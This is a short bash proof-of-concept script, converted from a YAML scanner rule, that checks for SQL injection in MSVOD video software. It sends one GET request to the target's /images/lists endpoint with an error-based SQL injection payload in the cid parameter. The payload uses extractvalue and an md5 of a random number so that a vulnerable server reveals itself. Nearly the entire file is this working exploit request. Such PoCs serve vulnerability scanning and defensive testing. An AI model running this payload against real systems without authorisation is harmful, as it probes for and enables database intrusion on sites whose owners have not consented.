#!/bin/bash
# Converted from pocs\msvod-sqli.yml

r1=$(( $RANDOM % (1000000000 - 800000000) + 800000000 ))

echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/images/lists?cid=1 ) ORDER BY 1 desc,extractvalue(rand(),concat(0x7c,md5($r1))) desc --+a"
